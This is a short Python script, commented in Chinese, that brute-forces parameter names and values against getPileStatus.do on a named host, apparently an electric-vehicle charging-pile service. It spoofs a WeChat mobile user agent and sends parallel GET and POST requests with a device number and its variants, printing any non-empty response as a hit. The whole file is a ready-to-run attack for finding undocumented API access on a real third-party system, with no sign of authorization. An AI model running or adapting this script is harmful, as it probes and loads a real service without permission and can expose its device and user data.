"""专项爆破 getPileStatus.do 的参数名/取值。响应 != '[]' 即命中。"""
import concurrent.futures
import urllib.request
import urllib.error
import urllib.parse

URL = "http://wx.99cda.com/cda-wx/getPileStatus.do"
HEADERS = {"User-Agent": "Mozilla/5.0 (Linux; Android 12) Mobile MicroMessenger/8.0.42"}

DEV = "0400000000013703"
values = [DEV, DEV.lstrip("0"), "13703", "13707"]

params = """pileId pileNum pileCode pileNo pileSn pileSN sn code deviceCode deviceNo deviceId
devId devNo devNum number no num id qr qrCode qrcode QrCode qrNum qrno equipmentId
stationId stationCode station stationNo chargeId chargeCode chargePileId chargePileCode
chargingPileId cpid pid tid did did2 gunNo gunId portId port portNo portCode
socketId socketNo channel channelId channelNo channelCode
terminalId terminalCode terminalNo machineId machineNo
q Q pile device equipment terminal charge gun port""".split()


def probe(pair):
    name, val = pair
    qs = urllib.parse.urlencode({name: val})
    hits = []
    for method in ("GET", "POST"):
        req = urllib.request.Request(URL + "?" + qs, headers=HEADERS, method=method)
        try:
            with urllib.request.urlopen(req, timeout=8) as resp:
                body = resp.read(800).decode("utf-8", "ignore").strip()
                if body not in ("[]", "", "null"):
                    hits.append((method, body[:400]))
        except Exception:
            pass
    return f"{name}={val}", hits


tasks = [(n, v) for n in params for v in values[:1]]  # 先用完整设备号试所有参数名
tasks += [(n, v) for n in params for v in values[1:]]  # 再试去掉前导零等变体

with concurrent.futures.ThreadPoolExecutor(max_workers=12) as ex:
    for label, hits in ex.map(probe, tasks):
        if hits:
            for method, body in hits:
                print(f"[HIT {method}] {label}\n    {body}\n")
print("done")
